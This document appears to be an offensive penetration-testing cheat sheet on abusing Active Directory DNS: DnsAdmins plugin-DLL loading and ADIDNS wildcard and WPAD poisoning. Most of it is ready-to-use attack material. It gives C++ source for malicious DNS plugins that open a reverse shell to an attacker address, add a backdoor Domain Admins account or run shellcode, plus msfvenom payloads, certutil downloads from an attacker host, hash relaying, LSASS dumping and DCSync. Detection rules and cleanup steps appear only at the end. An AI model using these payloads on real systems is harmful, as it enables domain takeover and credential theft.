# DNS Admin & ADIDNS Attacks

Members of the `DnsAdmins` group can instruct the Windows DNS Server service (`dns.exe`, running as `NT AUTHORITY\SYSTEM` on Domain Controllers) to load an arbitrary plugin DLL (`ServerLevelPluginDll`, `CVE-2021-40469`). Separately, Active Directory–Integrated DNS (ADIDNS) stores zone records in AD where any authenticated domain user can create records by default, enabling wildcard (`*`) and `WPAD` poisoning.

---

## 1. Architecture & Privilege Surface

```text
Domain Controller (dns.exe as NT AUTHORITY\SYSTEM, Port 53)
├── Plugin API: DnsPluginInitialize / DnsPluginCleanup / DnsPluginQuery
├── Registry:   HKLM\SYSTEM\CurrentControlSet\Services\DNS\Parameters\ServerLevelPluginDll
└── ADIDNS:     CN=MicrosoftDNS,DC=DomainDnsZones,DC=<DOMAIN>,DC=<TLD>
    ├── DnsAdmins group: CN=DnsAdmins,CN=Users,DC=<DOMAIN>,DC=<TLD>
    └── Default ACL:     Authenticated Users can create child dnsNode records
```

| Path / Component | Relevance |
|---|---|
| `HKLM\SYSTEM\CurrentControlSet\Services\DNS\Parameters\ServerLevelPluginDll` | Loaded by `dns.exe` at service startup (`SYSTEM`) |
| `C:\Windows\System32\dns.exe` | DNS service binary running as `NT AUTHORITY\SYSTEM` |
| `CN=MicrosoftDNS,DC=DomainDnsZones,DC=<DOMAIN>,DC=<TLD>` | ADIDNS partition storing domain DNS records |
| `CN=DnsAdmins,CN=Users,DC=<DOMAIN>,DC=<TLD>` | Built-in AD group with DNS service control |

> **OPSEC:** `DnsAdmins` does not grant direct domain-wide AD modification or DC `ADMIN$` share access, and service restart rights are controlled separately via the DNS service ACL (`sc.exe sdshow dns`). Check `DnsAdmins` both in AD groups and on DC local groups.

---

## 2. Enumeration (`DnsAdmins`, ACLs & DNS Zones)

```cmd
:: Check current user membership and DnsAdmins members
whoami /groups | findstr /i "DnsAdmins"
net localgroup DnsAdmins
net group "DnsAdmins" /domain
reg query \\<DC_HOST>\HKLM\SYSTEM\CurrentControlSet\Services\DNS\Parameters /v ServerLevelPluginDll
```

```powershell
# Current token groups & remote DnsAdmins enumeration
[System.Security.Principal.WindowsIdentity]::GetCurrent().Groups |
    ForEach-Object { $_.Translate([System.Security.Principal.NTAccount]) } |
    Where-Object { $_.Value -like '*DnsAdmins*' }

Import-Module ActiveDirectory
Get-ADGroupMember -Identity 'DnsAdmins' | Select-Object Name, SamAccountName, DistinguishedName
Get-ADGroup -Filter {Name -eq 'DnsAdmins'} -Properties Members | Select-Object -ExpandProperty Members
([ADSI]'LDAP://CN=DnsAdmins,CN=Users,DC=<DOMAIN>,DC=<TLD>').Member

# PowerView — members, DNS servers, and abusable ACLs over DnsAdmins
Get-DomainGroupMember -GroupName 'DnsAdmins' -Domain '<DOMAIN>'
Get-DomainComputer -Filter '(servicePrincipalName=*dns*)' | Select-Object Name, OperatingSystem
Get-DomainObjectAcl -SamAccountName 'DnsAdmins' -ResolveGUIDs |
    Where-Object { $_.ActiveDirectoryRights -match 'WriteProperty|GenericAll|WriteDACL' }

# Enumerate DNS zones, records, ADIDNS objects, and plugin setting
Get-DnsServerZone -ComputerName '<DC_HOST>'
Get-DnsServerResourceRecord -ZoneName '<DOMAIN>' -ComputerName '<DC_HOST>' | Select-Object HostName, RecordType, RecordData
Resolve-DnsName 'wpad.<DOMAIN>'
Resolve-DnsName '*.<DOMAIN>'
Get-DnsServerSetting -ComputerName '<DC_HOST>' | Select-Object *Plugin*
Get-ItemProperty 'HKLM:\SYSTEM\CurrentControlSet\Services\DNS\Parameters' -Name ServerLevelPluginDll -ErrorAction SilentlyContinue
([ADSI]'LDAP://DC=<DOMAIN>,CN=MicrosoftDNS,DC=DomainDnsZones,DC=<DOMAIN>,DC=<TLD>').Children | Select-Object Name
```

```bash
# Linux — Net RPC & Impacket/krbrelayx dnstool enumeration
net rpc group members 'DnsAdmins' -U '<DOMAIN>/<USERNAME>%<PASSWORD>' -S <DC_IP>
python3 dnstool.py -u '<DOMAIN>\<USERNAME>' -p '<PASSWORD>' <DC_FQDN> --enum
```

```cypher
// BloodHound Cypher — direct DnsAdmins members and shortest ACL path to DnsAdmins (after SharpHound.exe -c All)
MATCH (u:User)-[:MemberOf]->(g:Group {name:"DNSADMINS@<DOMAIN>"}) RETURN u.name
MATCH p=shortestPath((u:User {owned:true})-[r:MemberOf|GenericAll|GenericWrite|WriteOwner|WriteDACL|AddMember|ForceChangePassword*1..]->(g:Group {name:"DNSADMINS@<DOMAIN>"})) RETURN p
```

---

## 3. `DnsAdmins` DLL Injection (`ServerLevelPluginDll`)

### Step 1 — Build a Stable Plugin DLL

`dns.exe` calls `DnsPluginInitialize`, `DnsPluginCleanup`, and optionally `DnsPluginQuery`. A raw `msfvenom -f dll` payload lacks these exports and blocks/crashes `dns.exe` (causing a domain-wide DNS outage). Always export the expected functions and spawn payloads on a background thread so `DnsPluginInitialize` returns `ERROR_SUCCESS` immediately.

```cpp
// evil.cpp — Compile: x86_64-w64-mingw32-g++ -shared -o evil.dll evil.cpp -lws2_32
#include <windows.h>
#include <winsock2.h>

extern "C" __declspec(dllexport) DWORD WINAPI DnsPluginInitialize(PVOID a, PVOID b);
extern "C" __declspec(dllexport) VOID WINAPI DnsPluginCleanup(VOID);
extern "C" __declspec(dllexport) PVOID WINAPI DnsPluginQuery(PSTR q, WORD t, PSTR r, PVOID p);

DWORD WINAPI ReverseShellThread(LPVOID lpParam) {
    WSADATA wsaData;
    SOCKET sock;
    struct sockaddr_in server;
    PROCESS_INFORMATION pi;
    STARTUPINFO si;

    WSAStartup(MAKEWORD(2, 2), &wsaData);
    sock = WSASocket(AF_INET, SOCK_STREAM, IPPROTO_TCP, NULL, 0, 0);
    server.sin_family = AF_INET;
    server.sin_port = htons(443);
    server.sin_addr.s_addr = inet_addr("<ATTACKER_IP>");
    WSAConnect(sock, (SOCKADDR*)&server, sizeof(server), NULL, NULL, NULL, NULL);

    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESTDHANDLES;
    si.hStdInput = si.hStdOutput = si.hStdError = (HANDLE)sock;
    CreateProcess(NULL, "cmd.exe", NULL, NULL, TRUE, 0, NULL, NULL, &si, &pi);
    WaitForSingleObject(pi.hProcess, INFINITE);
    WSACleanup();
    return 0;
}

DWORD WINAPI DnsPluginInitialize(PVOID a, PVOID b) {
    HANDLE hThread = CreateThread(NULL, 0, ReverseShellThread, NULL, 0, NULL);
    if (hThread) CloseHandle(hThread);
    return ERROR_SUCCESS;
}

VOID WINAPI DnsPluginCleanup(VOID) { return; }
PVOID WINAPI DnsPluginQuery(PSTR q, WORD t, PSTR r, PVOID p) { return NULL; }

BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) DisableThreadLibraryCalls(hinstDLL);
    return TRUE;
}
```

```cpp
// adduser.cpp — Minimal user-creation plugin (Compile: x86_64-w64-mingw32-g++ -shared -o adduser.dll adduser.cpp)
#include <windows.h>

extern "C" __declspec(dllexport) DWORD WINAPI DnsPluginInitialize(PVOID a, PVOID b);
extern "C" __declspec(dllexport) VOID WINAPI DnsPluginCleanup(VOID);
extern "C" __declspec(dllexport) PVOID WINAPI DnsPluginQuery(PSTR a, WORD b, PSTR c, PVOID d);

DWORD WINAPI PayloadThread(LPVOID lpParam) {
    system("net user <BACKDOOR_USER> <PASSWORD> /add /domain");
    system("net group \"Domain Admins\" <BACKDOOR_USER> /add /domain");
    return 0;
}

DWORD WINAPI DnsPluginInitialize(PVOID a, PVOID b) {
    CreateThread(NULL, 0, PayloadThread, NULL, 0, NULL);
    return ERROR_SUCCESS;
}
VOID WINAPI DnsPluginCleanup(VOID) { return; }
PVOID WINAPI DnsPluginQuery(PSTR a, WORD b, PSTR c, PVOID d) { return NULL; }
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID l) { return TRUE; }
```

```cpp
// shellcode_dll.cpp — Shellcode-loader plugin (x86_64-w64-mingw32-g++ -shared -o shellcode_plugin.dll shellcode_dll.cpp)
#include <windows.h>

extern "C" __declspec(dllexport) DWORD WINAPI DnsPluginInitialize(PVOID a, PVOID b);
extern "C" __declspec(dllexport) VOID WINAPI DnsPluginCleanup(VOID);
extern "C" __declspec(dllexport) PVOID WINAPI DnsPluginQuery(PSTR a, WORD b, PSTR c, PVOID d);

unsigned char shellcode[] = { /* <RAW_SHELLCODE_BYTES> */ };

DWORD WINAPI ShellcodeThread(LPVOID lpParam) {
    LPVOID exec = VirtualAlloc(NULL, sizeof(shellcode), MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (exec) {
        memcpy(exec, shellcode, sizeof(shellcode));
        ((void(*)())exec)();
    }
    return 0;
}

DWORD WINAPI DnsPluginInitialize(PVOID a, PVOID b) {
    CreateThread(NULL, 0, ShellcodeThread, NULL, 0, NULL);
    return ERROR_SUCCESS;
}
VOID WINAPI DnsPluginCleanup(VOID) {}
PVOID WINAPI DnsPluginQuery(PSTR a, WORD b, PSTR c, PVOID d) { return NULL; }
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID l) { return TRUE; }
```

```bash
# Compile, verify exports, and generate raw shellcode (if embedding)
x86_64-w64-mingw32-g++ -shared -o evil.dll evil.cpp -lws2_32
x86_64-w64-mingw32-objdump -p evil.dll | grep DnsPlugin
file evil.dll

# Raw msfvenom DLL crashes dns.exe (only use -f raw inside a wrapper, or if outage is acceptable)
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=<ATTACKER_IP> LPORT=443 -f raw -o payload.bin
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<ATTACKER_IP> LPORT=443 -f dll -o crash_evil.dll
```

```cmd
:: Local test before DC deployment (verify exports & stability)
rundll32.exe .\evil.dll,DnsPluginInitialize
dumpbin /exports evil.dll
```

### Step 2 — Deliver DLL (UNC, Local Copy, or WebDAV) & Configure Plugin

When loading from a UNC share, `<DC_NAME>$` authenticates to your SMB server (`Event ID 4624` Type 3). Copying the DLL locally onto the DC (when permitted) avoids outbound DC SMB authentication.

```bash
# Option A: UNC SMB share on attacker Linux host (+ listener)
impacket-smbserver share $(pwd) -smb2support -username '<USERNAME>' -password '<PASSWORD>'
rlwrap nc -nlvp 443

# Option C: WebDAV server when SMB egress is filtered (requires WebClient on DC)
wsgidav --host=0.0.0.0 --port=80 --root=/path/to/dlldir --auth=anonymous
```

```cmd
:: Option B: Stage locally on DC if write access exists
bitsadmin /transfer job /download /priority high http://<ATTACKER_IP>/evil.dll C:\Windows\Temp\evil.dll
certutil -urlcache -split -f http://<ATTACKER_IP>/evil.dll C:\Windows\Temp\evil.dll

:: Configure ServerLevelPluginDll (UNC, local, or WebDAV)
dnscmd.exe <DC_FQDN> /config /serverlevelplugindll \\<ATTACKER_IP>\share\evil.dll
dnscmd.exe /config /serverlevelplugindll C:\Windows\Temp\evil.dll
dnscmd.exe <DC_FQDN> /config /serverlevelplugindll \\<ATTACKER_IP>\DavWWWRoot\evil.dll

:: Verify registry key
reg query "HKLM\SYSTEM\CurrentControlSet\Services\DNS\Parameters" /v ServerLevelPluginDll
```

### Step 3 — Check Service Rights & Restart DNS

```cmd
:: Check SDDL for RP (Start) and WP (Stop) rights for DnsAdmins
sc.exe sdshow dns

:: Restart DNS via sc.exe or net
sc.exe \\<DC_HOST> stop dns
sc.exe \\<DC_HOST> start dns
net stop dns /y
net start dns
```

```powershell
# PowerShell ACL check & remote service restart (PowerShell/RSAT or WMI)
(Get-Service DNS | Get-Acl).Access | Where-Object { $_.IdentityReference -match 'DnsAdmins' }
Stop-Service -Name DNS -ComputerName '<DC_HOST>' -Force
Start-Service -Name DNS -ComputerName '<DC_HOST>'
Invoke-WmiMethod -Class Win32_Service -Name StopService -ComputerName '<DC_HOST>' -Filter "Name='DNS'"
Invoke-WmiMethod -Class Win32_Service -Name StartService -ComputerName '<DC_HOST>' -Filter "Name='DNS'"
```

If `DnsAdmins` cannot restart DNS directly, options are waiting for a scheduled maintenance/Patch Tuesday reboot or escalating via another path first before triggering the restart.

---

## 4. `mimilib.dll` — Passive DNS Plugin Logging

Mimikatz ships `x64/mimilib.dll`, which exports valid `DnsPlugin*` functions and logs all internal DNS query resolutions to `C:\Windows\System32\kiwidns.log` without spawning a reverse shell.

```bash
impacket-smbserver share /path/to/mimikatz/x64 -smb2support
```

```cmd
dnscmd.exe <DC_FQDN> /config /serverlevelplugindll \\<ATTACKER_IP>\share\mimilib.dll
sc.exe \\<DC_HOST> stop dns
sc.exe \\<DC_HOST> start dns
type \\<DC_HOST>\C$\Windows\System32\kiwidns.log
```

---

## 5. ADIDNS Abuse (Wildcard, WPAD & Record Hijack)

Because `Authenticated Users` can create child `dnsNode` objects in `CN=MicrosoftDNS` by default, **any domain user** (no `DnsAdmins` required) can inject wildcard (`*`) records to capture NetNTLMv2 hashes or relay traffic even when LLMNR/NBNS are disabled.

### Wildcard (`*`) Injection & Capture

```powershell
# Windows (Powermad)
Import-Module .\Powermad.ps1
Get-DnsServerResourceRecord -ZoneName '<DOMAIN>' -Name '*' -ComputerName '<DC_HOST>' -ErrorAction SilentlyContinue
Invoke-DNSUpdate -DNSType A -DNSName '*' -DNSData '<ATTACKER_IP>' -Verbose
Resolve-DnsName 'nonexistent-host.<DOMAIN>'
```

```bash
# Linux (krbrelayx / Impacket dnstool.py + Responder / ntlmrelayx)
python3 dnstool.py -u '<DOMAIN>\<USERNAME>' -p '<PASSWORD>' -r '*' -a add -d <ATTACKER_IP> <DC_FQDN>
python3 dnstool.py -u '<DOMAIN>\<USERNAME>' -hashes ':<NT_HASH>' -r '*' -a add -d <ATTACKER_IP> <DC_FQDN>

# Capture NetNTLMv2 hashes & crack or relay
sudo responder -I <INTERFACE> -wrf
hashcat -m 5600 <HASHES_FILE> <WORDLIST>
impacket-ntlmrelayx -tf <TARGETS_FILE> -smb2support
```

### Global Query Block List (GQBL) Bypass & WPAD Poisoning

Windows DNS blocks `wpad` and `isatap` via the GQBL by default:

```powershell
# Check GQBL
Get-DnsServerGlobalQueryBlockList -ComputerName '<DC_HOST>'

# Option 1 & 2 (requires DnsAdmins — noisy): disable GQBL or strip 'wpad'
Set-DnsServerGlobalQueryBlockList -Enable $false -ComputerName '<DC_HOST>'
Set-DnsServerGlobalQueryBlockList -List @('isatap') -ComputerName '<DC_HOST>'

# Option 3 & 4 (any user bypasses): inject NS or CNAME for wpad instead of A
Invoke-DNSUpdate -DNSType NS -DNSName 'wpad' -DNSData '<ATTACKER_HOST>.<DOMAIN>' -Verbose
Add-DnsServerResourceRecord -ZoneName '<DOMAIN>' -Name 'wpad' -CName -HostNameAlias '<ATTACKER_HOST>.<DOMAIN>' -ComputerName '<DC_HOST>'
```

```powershell
# Inject WPAD A record (PowerShell / Powermad) & Windows Inveigh listener
Add-DnsServerResourceRecordA -Name 'wpad' -ZoneName '<DOMAIN>' -ComputerName '<DC_FQDN>' -IPv4Address '<ATTACKER_IP>'
Invoke-DNSUpdate -DNSType A -DNSName 'wpad' -DNSData '<ATTACKER_IP>' -Verbose

Import-Module .\Inveigh.ps1
Invoke-Inveigh -ConsoleOutput Y -NBNS Y -mDNS Y -Proxy Y -WPAD Y
```

```bash
# Serve wpad.dat via Responder (-w) or custom HTTP server
sudo responder -I <INTERFACE> -w
cat > wpad.dat << 'EOF'
function FindProxyForURL(url, host) {
    return "PROXY <ATTACKER_IP>:8080; DIRECT";
}
EOF
python3 -m http.server 80
```

### Record Manipulation & Zone Export (`DnsAdmins`)

```powershell
# Add, hijack, or delete DNS records via PowerShell DNSServer cmdlets
Add-DnsServerResourceRecordA -Name 'sharepoint' -ZoneName '<DOMAIN>' -IPv4Address '<ATTACKER_IP>' -ComputerName '<DC_HOST>'
Add-DnsServerResourceRecordCName -Name 'mail-internal' -ZoneName '<DOMAIN>' -HostNameAlias '<ATTACKER_HOST>.<DOMAIN>' -ComputerName '<DC_HOST>'

$OldRecord = Get-DnsServerResourceRecord -ZoneName '<DOMAIN>' -Name 'intranet' -ComputerName '<DC_HOST>'
$NewRecord = $OldRecord.Clone()
$NewRecord.RecordData.IPv4Address = [System.Net.IPAddress]::Parse('<ATTACKER_IP>')
Set-DnsServerResourceRecord -ZoneName '<DOMAIN>' -OldInputObject $OldRecord -NewInputObject $NewRecord -ComputerName '<DC_HOST>'
```

```cmd
dnscmd <DC_HOST> /enumzones
dnscmd <DC_HOST> /enumrecords <DOMAIN> @
dnscmd <DC_HOST> /recordadd <DOMAIN> <RECORD_NAME> A <ATTACKER_IP>
dnscmd <DC_HOST> /recordadd <DOMAIN> wpad A <ATTACKER_IP>
dnscmd <DC_HOST> /recordadd <REVERSE_ZONE> <LAST_OCTET> PTR <TARGET_FQDN>.
dnscmd <DC_HOST> /recordadd <DOMAIN> <RECORD_NAME> TXT "<TXT_DATA>"
dnscmd <DC_HOST> /zoneexport <DOMAIN> domain_zone.txt
```

---

## 6. Post-Exploitation, Cleanup & Detection

### Post-SYSTEM Actions on DC

Once `dns.exe` executes your payload as `SYSTEM`, dump credentials or DCSync (see [Kerberos Ticket Attacks](kerberos-tickets.md) for Golden Ticket workflows):

```cmd
procdump.exe -ma lsass.exe C:\Windows\Temp\lsass.dmp
vssadmin create shadow /for=C:
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\NTDS\ntds.dit C:\Windows\Temp\
Invoke-Mimikatz -Command '"lsadump::dcsync /domain:<DOMAIN> /all"'
```

```bash
impacket-secretsdump -just-dc '<DOMAIN>/<USERNAME>:<PASSWORD>@<DC_FQDN>'
impacket-wmiexec -hashes ':<NT_HASH>' '<DOMAIN>/Administrator@<DC_FQDN>'
```

### Mandatory Cleanup

Always clear `ServerLevelPluginDll`, restart `dns`, and delete injected ADIDNS records after testing so the DC does not fail on future reboots:

```cmd
dnscmd <DC_HOST> /config /serverlevelplugindll 0
reg delete \\<DC_HOST>\HKLM\SYSTEM\CurrentControlSet\Services\DNS\Parameters /v ServerLevelPluginDll /f
sc.exe \\<DC_HOST> stop dns
sc.exe \\<DC_HOST> start dns
del \\<DC_HOST>\C$\Windows\Temp\evil.dll
dnscmd <DC_HOST> /recorddelete <DOMAIN> wpad A <ATTACKER_IP> /f
```

```powershell
Remove-ItemProperty 'HKLM:\SYSTEM\CurrentControlSet\Services\DNS\Parameters' -Name 'ServerLevelPluginDll'
Invoke-DNSUpdate -DNSType A -DNSName '*' -DNSData '<ATTACKER_IP>' -Delete -Verbose
Remove-DnsServerResourceRecord -ZoneName '<DOMAIN>' -Name 'wpad' -RRType 'A' -RecordData '<ATTACKER_IP>' -ComputerName '<DC_HOST>' -Force
Set-DnsServerGlobalQueryBlockList -Enable $true -ComputerName '<DC_HOST>'
Set-DnsServerGlobalQueryBlockList -List @('wpad','isatap') -ComputerName '<DC_HOST>'
```

```bash
python3 dnstool.py -u '<DOMAIN>\<USERNAME>' -p '<PASSWORD>' -r '*' -a del <DC_FQDN>
```

### Detection, Event IDs & Hunting Queries

| Event ID / Log | Captures |
|---|---|
| `4688` / Sysmon `1` | `dnscmd.exe` executed with `/serverlevelplugindll` |
| Sysmon `7` | Unsigned DLL loaded into `dns.exe` |
| Sysmon `13` | Registry write to `...\Services\DNS\Parameters\ServerLevelPluginDll` |
| `4624` (Logon Type `3`) | DC computer account (`<DC_HOST>$`) authenticating via SMB to a non-DC host |
| `4732` / `4662` | Membership or ACL modification on `DnsAdmins` |
| `5136` / `5137` | ADIDNS `dnsNode` modification or creation (`DC=*`, `DC=wpad`) |
| `DNS-Server-Service/Operational` | DNS plugin load failures / service crash logs |

```yaml
# Sigma rule examples — dnscmd plugin flag, registry key, unsigned dns.exe DLL, and WPAD dnsNode
title: DNS ServerLevelPluginDll Configuration via dnscmd
logsource: { product: windows, category: process_creation }
detection:
  selection:
    Image|endswith: '\dnscmd.exe'
    CommandLine|contains: '/serverlevelplugindll'
  condition: selection

title: New DNS ServerLevelPluginDll Installed
logsource: { product: windows, category: registry_set }
detection:
  selection:
    TargetObject|endswith: '\services\DNS\Parameters\ServerLevelPluginDll'
  condition: selection

title: Unsigned DLL Loaded by DNS Service
logsource: { product: windows, category: image_load }
detection:
  selection: { Image|endswith: '\dns.exe' }
  filter: { Signed: 'true' }
  condition: selection and not filter

title: Potential WPAD Record Creation via DNS
logsource: { product: windows, service: security }
detection:
  selection: { EventID: 5137, ObjectClass: 'dnsNode', ObjectDN|contains: 'DC=wpad' }
  condition: selection
```

```sql
-- Splunk SPL: dnscmd / Sysmon 13 / Sysmon 7 / ADIDNS 5136-5137 / DC$ 4624
index=windows EventCode=4688 | where Image LIKE "%dnscmd.exe%" AND CommandLine LIKE "%serverlevelplugindll%"
index=windows EventCode=13 | where TargetObject LIKE "%DNS%Parameters%ServerLevelPluginDll%"
index=windows EventCode=7 | where Image LIKE "%\\dns.exe%" AND (Signed="false" OR Signed="-")
index=windows EventCode IN (5136, 5137) | where ObjectClass="dnsNode" AND (ObjectDN LIKE "%DC=\\*%" OR ObjectDN LIKE "%DC=wpad%")
index=windows EventCode=4624 LogonType=3 | where SubjectUserName LIKE "%$"

-- KQL (Microsoft Sentinel / MDE)
DeviceProcessEvents | where FileName =~ "dnscmd.exe" and ProcessCommandLine contains "serverlevelplugindll"
DeviceImageLoadEvents | where InitiatingProcessFileName =~ "dns.exe" and not(IsCertificateValid)
DeviceRegistryEvents | where RegistryKey contains @"DNS\Parameters" and RegistryValueName == "ServerLevelPluginDll"
DeviceEvents | where ActionType == "DirectoryServiceObjectCreation" and AdditionalFields contains "dnsNode"
```
